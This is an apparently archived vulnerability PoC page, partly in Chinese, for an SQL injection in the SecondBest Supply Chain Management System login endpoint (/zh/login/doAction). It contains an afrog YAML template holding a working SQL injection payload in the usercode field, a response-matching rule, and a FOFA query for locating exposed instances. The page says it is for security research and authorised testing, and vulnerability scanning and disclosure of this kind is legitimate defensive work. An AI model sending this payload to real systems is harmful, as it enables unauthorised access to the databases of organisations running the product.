---
title: 'secondbest-supply-chain-sqli: SecondBest Supply Chain Management System SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SecondBest Supply Chain Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secondbest-supply-chain-sqli.yaml
biupoc_url: https://poc.biu.life/ti/j4Z2R3_CXohQMPvilNvUiP0_2ccrmNj41DU29ZVltTbc_BzGTA34bqqj3-u_2yECg5xvdLBS7E4YGynGOQb8Ye-BwEJly-H_8wKfzUb19YsgQPoMHMsjt6ZAf32VBL68OKQ
references:
- https://www.netspi.com/blog/technical-blog/web-application-pentesting/second-order-sql-injection-with-stored-procedures-dns-based-egress/
- https://portswigger.net/kb/issues/00100210_sql-injection-second-order
- https://horizon3.ai/attack-research/disclosures/cve-2020-35700-exploiting-a-second-order-sql-injection-in-librenms-21-1-0/
- https://en.wikipedia.org/wiki/SQL_injection
- https://www.exploit-db.com/exploits/49239
- https://jlajara.gitlab.io/Second_order_sqli
---

# secondbest-supply-chain-sqli: SecondBest Supply Chain Management System SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j4Z2R3_CXohQMPvilNvUiP0_2ccrmNj41DU29ZVltTbc_BzGTA34bqqj3-u_2yECg5xvdLBS7E4YGynGOQb8Ye-BwEJly-H_8wKfzUb19YsgQPoMHMsjt6ZAf32VBL68OKQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SecondBest Supply Chain Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SecondBest Supply Chain Management System has a SQL injection vulnerability in the doAction login interface.The vulnerability exists in the usercode parameter which can be exploited to perform SQL injection attacks.FOFA: app="秒优科技-供应链管理系统"

## PoC

```yaml
id: secondbest-supply-chain-sqli
info:
  name: SecondBest Supply Chain Management System SQL Injection
  author: ZacharyZcR
  severity: high
  verified: true
  description: |
    SecondBest Supply Chain Management System has a SQL injection vulnerability in the doAction login interface.
    The vulnerability exists in the usercode parameter which can be exploited to perform SQL injection attacks.
    FOFA: app="秒优科技-供应链管理系统"
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%A7%92%E4%BC%98%E7%A7%91%E6%8A%80/%E7%A7%92%E4%BC%98%E7%A7%91%E6%8A%80-%E4%BE%9B%E5%BA%94%E9%93%BE%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FdoAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: secondbest,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /zh/login/doAction
      headers:
        Content-Type: application/json
      body: |
        {"usercode":"1'+(SELECT CHAR(83)+CHAR(87)+CHAR(119)+CHAR(105) WHERE 6635=6635 AND 2366 IN (SELECT (CHAR(113)+CHAR(98)+CHAR(98)+CHAR(122)+CHAR(113)+(SELECT (CASE WHEN (2366=2366) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(120)+CHAR(107)+CHAR(106)+CHAR(113))))+'","password":"1","remember":false,"ip":null,"city":null,"ISERP":"ISERP"}
    expression: response.status == 500 && response.body.bcontains(b'qbbzq1qxkjq')
expression: r0()
```

独立文件：[`pocs/2025/2025_secondbest-supply-chain-sqli-secondbest-supply-chain-management-system-sql-injection.yaml`](../../pocs/2025/2025_secondbest-supply-chain-sqli-secondbest-supply-chain-management-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secondbest-supply-chain-sqli.yaml
- https://www.netspi.com/blog/technical-blog/web-application-pentesting/second-order-sql-injection-with-stored-procedures-dns-based-egress/
- https://portswigger.net/kb/issues/00100210_sql-injection-second-order
- https://horizon3.ai/attack-research/disclosures/cve-2020-35700-exploiting-a-second-order-sql-injection-in-librenms-21-1-0/
- https://en.wikipedia.org/wiki/SQL_injection
- https://www.exploit-db.com/exploits/49239
- https://jlajara.gitlab.io/Second_order_sqli
